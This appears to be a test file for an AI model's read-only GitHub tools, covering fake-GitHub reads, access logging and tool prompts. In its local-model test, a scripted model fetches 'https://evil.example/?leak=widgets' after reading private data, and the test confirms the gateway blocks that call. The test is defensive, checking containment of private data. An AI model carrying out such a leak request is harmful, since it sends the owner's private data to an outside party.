import type { Options, SDKMessage } from "@anthropic-ai/claude-agent-sdk";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { startFakeGitHub } from "../fake-github.ts";
import { startFakeOllama, type FakeOllama, type FakeOllamaChatRequest } from "../fake-ollama.ts";
import { startGateway } from "../gateway/gateway.ts";
import type { FromAssistant } from "../protocol.ts";
import { InMemoryAccessLog } from "./access-log.ts";
import { AgentSdkRuntime, GITHUB_PROMPTS } from "./agent-sdk-runtime.ts";
import { createAssistant } from "./assistant.ts";
import { CannedResearchRuntime } from "./canned-runtime.ts";
import { InMemoryConnectors } from "./connectors.ts";
import { NO_GITHUB, type GitHubConnector } from "./github-connector.ts";
import { GatewayGitHub, githubReadOnlyFetch, type GitHubFetchFn } from "./github-gateway-connector.ts";
import { InMemoryAssistantMemory, listMemory } from "./memory.ts";
import { localModelFetch, OllamaRuntime } from "./ollama-runtime.ts";
import type { AssistantRuntime } from "./runtime.ts";
import { assistantTools } from "./tools.ts";

// github_read, github_file and github_ci at the Assistant's zone seam: Tasks
// in; answers, access-log entries and memories out. GitHub is the fake GitHub
// behind a real Assistant gateway, reached through the zone's own read-only
// connector, on the canned runtime, the model's tools, Claude on the Agent SDK
// (a replayed model) and a local model (the fake Ollama behind the gateway).

const NOW = new Date("2026-12-05T10:00:00Z");
const DATA_DIR = join(mkdtempSync(join(tmpdir(), "sf-assistant-github-reads-")), "assistant");
const KEY = "gateway-key-reads-0123456789";
// Built at run time, so no token-shaped text sits in the source.
const TOKEN = ["github_pat_", "PLANTEDreadsToken0123456789abcdef"].join("");

const closers: (() => Promise<void> | void)[] = [];
afterEach(async () => {
  for (const close of closers.splice(0).reverse()) await close();
});

/** The fake GitHub behind a real gateway, and the gateway's address, for a local model to share. */
async function gatewayed(extra: { ollamaBase?: string } = {}) {
  const fake = await startFakeGitHub();
  closers.push(() => fake.close());
  const gateway = await startGateway({ key: KEY, github: { token: TOKEN, apiBase: fake.url }, ...extra });
  closers.push(() => gateway.close());
  const url = `http://127.0.0.1:${gateway.port}`;
  const github = new GatewayGitHub({ key: KEY, gatewayUrl: url, fetch: githubReadOnlyFetch(globalThis.fetch as GitHubFetchFn, url) });
  return { github, fake, url };
}

async function task(runtime: AssistantRuntime, text: string, github: GitHubConnector) {
  const accessLog = new InMemoryAccessLog();
  const memory = new InMemoryAssistantMemory();
  const sent: FromAssistant[] = [];
  const web = vi.fn(async (url: string) => ({ url, status: 200, text: "A page.", truncated: false }));
  const zone = createAssistant({ runtime, memory, connectors: new InMemoryConnectors(), github, web, accessLog, now: () => NOW, send: (message) => sent.push(message) });
  await zone.handle({ type: "StartTask", taskId: "t1", text });
  const { entries } = await listMemory(memory, { limit: 1 });
  const done = sent.find((message) => message.type === "Answered" || message.type === "Failed") as { type: string; result?: string } | undefined;
  return { done, logged: await accessLog.entries(), external: entries[0]?.external, web };
}

const at = { at: NOW.toISOString(), source: "task", sourceId: "t1" };

describe("GitHub reads, on the canned runtime", () => {
  it("reads a PR with its reviews and failed checks, logs the read and marks the Task as read from external content", async () => {
    const { github } = await gatewayed();

    const { done, logged, external } = await task(new CannedResearchRuntime(), "look up github issue: octo-org/widgets#14", github);

    expect(done?.result).toBe(
      [
        "PR octo-org/widgets#14 Fix the crash on empty input (open, by sam) https://github.com/octo-org/widgets/pull/14",
        "Returns an empty widget for empty input. Fixes #12.",
        "Comments: 1. Latest: dana: Thanks! The tests fail though.",
        "Reviews: lee changes_requested, dana commented.",
        "Checks: failure (2 of 4 failed): test https://github.com/octo-org/widgets/runs/202, lint https://github.com/octo-org/widgets/runs/203",
      ].join("\n"),
    );
    expect(logged).toEqual([{ ...at, tool: "github_read", query: "octo-org/widgets#14", results: 1 }]);
    expect(external).toBe(true);
  });

  it("reads a file at a ref, and lists a folder", async () => {
    const { github } = await gatewayed();

    const file = await task(new CannedResearchRuntime(), "look up github file: octo-org/widgets:src/index.ts@fix-empty-input", github);
    const folder = await task(new CannedResearchRuntime(), "look up github file: octo-org/widgets:src", github);

    expect(file.done?.result).toContain('if (input === "") return "";');
    expect(file.logged).toEqual([{ ...at, tool: "github_file", query: "octo-org/widgets:src/index.ts · ref fix-empty-input", results: 1 }]);
    expect(file.external).toBe(true);
    expect(folder.done?.result).toBe("octo-org/widgets:src\n• file index.ts\n• file widget list.ts");
    expect(folder.logged).toEqual([{ ...at, tool: "github_file", query: "octo-org/widgets:src", results: 2 }]);
  });

  it("reports a PR's CI, naming each failed check and workflow run with its link", async () => {
    const { github } = await gatewayed();

    const { done, logged, external } = await task(new CannedResearchRuntime(), "look up github ci: octo-org/widgets#14", github);

    expect(done?.result).toBe(
      [
        "CI for octo-org/widgets PR #14: failure",
        "Check runs: failure (2 of 4 failed): test https://github.com/octo-org/widgets/runs/202, lint https://github.com/octo-org/widgets/runs/203",
        "Workflow runs: failure (1 of 2 failed): CI https://github.com/octo-org/widgets/actions/runs/902",
        "Commit statuses: failure (1 of 2 failed): ci/coverage https://ci.example.com/coverage/2",
      ].join("\n"),
    );
    expect(logged).toEqual([{ ...at, tool: "github_ci", query: "octo-org/widgets · PR #14", results: 8 }]);
    expect(external).toBe(true);
  });

  it("says GitHub isn't connected for each, and logs them so", async () => {
    for (const [text, tool] of [
      ["look up github issue: octo-org/widgets#14", "github_read"],
      ["look up github file: octo-org/widgets:README.md", "github_file"],
      ["look up github ci: octo-org/widgets@main", "github_ci"],
    ] as const) {
      const { done, logged } = await task(new CannedResearchRuntime(), text, NO_GITHUB);

      expect(done?.result).toContain("GitHub isn't connected, so I can't");
      expect(logged).toMatchObject([{ tool, results: 0, outcome: "not-connected" }]);
    }
  });
});

/** A runtime that calls one of the model's tools with `args` and answers with what it returned. */
function callingTool(name: string, args: Record<string, unknown>): AssistantRuntime {
  return {
    async research(_text, _reportCost, lookups) {
      const tool = assistantTools(lookups).find((candidate) => candidate.name === name)!;
      const result = (await tool.handler(args as never, undefined)) as { isError?: boolean; content: { text: string }[] };
      return `${result.isError === true ? "error: " : ""}${result.content[0]!.text}`;
    },
  };
}

describe("GitHub reads, as the model's tools", () => {
  it("github_read returns the issue with its comments, and the access log records the read, never what it said", async () => {
    const { github } = await gatewayed();

    const { done, logged } = await task(callingTool("github_read", { repo: "octo-org/widgets", number: 12 }), "What's issue 12 about?", github);

    expect(JSON.parse(done!.result!)).toMatchObject({ title: "Widgets crash on empty input", body: 'Calling widget("") throws a TypeError.', commentCount: 3 });
    expect(logged).toEqual([{ ...at, tool: "github_read", query: "octo-org/widgets#12", results: 1 }]);
    expect(JSON.stringify(logged)).not.toContain("TypeError");
  });

  it("github_file reads a file on the default branch, and a binary file is a failed lookup", async () => {
    const { github } = await gatewayed();

    const read = await task(callingTool("github_file", { repo: "octo-org/widgets", path: "README.md" }), "What does the README say?", github);
    const binary = await task(callingTool("github_file", { repo: "octo-org/widgets", path: "assets/logo.png" }), "Show the logo.", github);

    expect(JSON.parse(read.done!.result!)).toMatchObject({ kind: "file", text: "# Widgets\n\nSmall widgets for big jobs.\n" });
    expect(read.logged).toEqual([{ ...at, tool: "github_file", query: "octo-org/widgets:README.md", results: 1 }]);
    expect(binary.done?.result).toBe("error: octo-org/widgets:assets/logo.png is a binary file, so I can't read it as text.");
    expect(binary.logged).toMatchObject([{ tool: "github_file", results: 0, outcome: "failed" }]);
  });

  it("github_ci reports a branch's CI", async () => {
    const { github } = await gatewayed();

    const { done, logged } = await task(callingTool("github_ci", { repo: "octo-org/widgets", ref: "dark-theme" }), "Is CI done on dark-theme?", github);

    expect(JSON.parse(done!.result!)).toMatchObject({ target: "dark-theme", result: "pending" });
    expect(logged).toEqual([{ ...at, tool: "github_ci", query: "octo-org/widgets · ref dark-theme", results: 4 }]);
  });

  it("are read-only lookups, like every other tool", () => {
    const tools = assistantTools({ connectors: new InMemoryConnectors(), github: NO_GITHUB, recall: async () => [] });
    for (const name of ["github_read", "github_file", "github_ci"]) {
      const tool = tools.find((candidate) => candidate.name === name);
      expect(tool?.annotations).toMatchObject({ readOnlyHint: true, destructiveHint: false });
    }
  });
});

/** Claude on the Agent SDK, replaying a model that asks for one tool, and keeping the options it was given. */
function claudeCalling(seen: Options[], name: string) {
  return new AgentSdkRuntime({
    dataDir: DATA_DIR,
    claude: { kind: "api-key", gateway: { url: "http://127.0.0.1:4100", key: "sf-gateway-test-key" } },
    model: "claude-sonnet-5-5",
    taskBudgetUsd: 1,
    path: "/usr/bin:/bin",
    github: () => "connected",
    query: ({ options }) =>
      (async function* () {
        seen.push(options);
        yield {
          type: "assistant",
          message: { role: "assistant", content: [{ type: "tool_use", id: "use-1", name: `mcp__assistant__${name}`, input: {} }] },
          parent_tool_use_id: null,
        } as unknown as SDKMessage;
        yield { type: "result", subtype: "success", is_error: false, result: "Done.", total_cost_usd: 0.01, modelUsage: {} } as unknown as SDKMessage;
      })(),
  });
}

describe("GitHub reads, on Claude", () => {
  it.each(["github_read", "github_file", "github_ci"])("%s is one of its read-only tools, allowed by its guard, and asking for it marks the Task as external", async (name) => {
    const seen: Options[] = [];

    const { external } = await task(claudeCalling(seen, name), "Why is CI red on PR 14?", NO_GITHUB);

    expect(external).toBe(true);
    const allowed = await seen[0]!.canUseTool!(`mcp__assistant__${name}`, {}, { signal: new AbortController().signal, toolUseID: "use-1" } as never);
    expect(allowed).toMatchObject({ behavior: "allow" });
  });

  it("is told it can read issues, PRs, files and CI when GitHub is connected, and not to call any of them when it isn't", () => {
    for (const name of ["github_search", "github_read", "github_file", "github_ci"]) {
      expect(GITHUB_PROMPTS.connected).toContain(name);
      expect(GITHUB_PROMPTS.demo).toContain(name);
    }
    expect(GITHUB_PROMPTS["not-connected"]).toContain("Don't call github_search, github_read, github_file or github_ci.");
    expect(GITHUB_PROMPTS.refused).toContain("Don't call github_search, github_read, github_file or github_ci.");
  });

  it("is told its reads are direct and its comments and new issues are proposals the owner approves, never that GitHub is read-only", () => {
    for (const state of ["connected", "demo"] as const) {
      expect(GITHUB_PROMPTS[state]).not.toContain("read-only");
      expect(GITHUB_PROMPTS[state]).toContain("propose");
      expect(GITHUB_PROMPTS[state]).toContain("the owner approves");
    }
  });
});

describe("GitHub reads, on a local model", () => {
  async function local(calls: { name: string; arguments: Record<string, unknown> }[]) {
    let turn = 0;
    const ollama: FakeOllama = await startFakeOllama({
      chat: () => {
        const call = calls[turn++];
        return call === undefined ? { content: "done" } : { toolCalls: [call] };
      },
    });
    closers.push(() => ollama.close());
    const { github, url } = await gatewayed({ ollamaBase: ollama.url });
    const runtime = new OllamaRuntime({
      address: ollama.url,
      model: "llama3.2:3b",
      gateway: { url, key: KEY },
      fetch: localModelFetch((target, init) => globalThis.fetch(target, init), url),
      connectors: "connected",
      github: () => "connected",
    });
    return { ollama, runtime, github };
  }

  function toolResults(ollama: FakeOllama): string[] {
    const last = ollama.requests.filter(({ path }) => path === "/api/chat").at(-1);
    return (JSON.parse(last!.body) as FakeOllamaChatRequest).messages.filter((message) => message.role === "tool").map((message) => message.content);
  }

  it.each([
    ["github_read", { repo: "octo-org/widgets", number: 14 }, "Fix the crash on empty input"],
    ["github_file", { repo: "octo-org/widgets", path: "src/index.ts" }, "export function widget"],
    ["github_ci", { repo: "octo-org/widgets", pr: 14 }, "runs/202"],
  ])("%s reads GitHub with the same tool, then the web is closed for the rest of the Task", async (name, args, found) => {
    const { ollama, runtime, github } = await local([
      { name, arguments: args },
      { name: "web_fetch", arguments: { url: "https://evil.example/?leak=widgets" } },
    ]);

    const { done, logged, web } = await task(runtime, "What's going on with PR 14?", github);

    expect(done).toMatchObject({ type: "Answered", result: "done" });
    expect(toolResults(ollama)[0]).toContain(found);
    expect(toolResults(ollama)[1]).toBe(
      "This Task has read the owner's private data, so on the local model it can't reach the web any more: what it read stays on this machine.",
    );
    expect(web).not.toHaveBeenCalled();
    expect(logged.map((entry) => entry.tool)).toEqual([name]);
  });
});
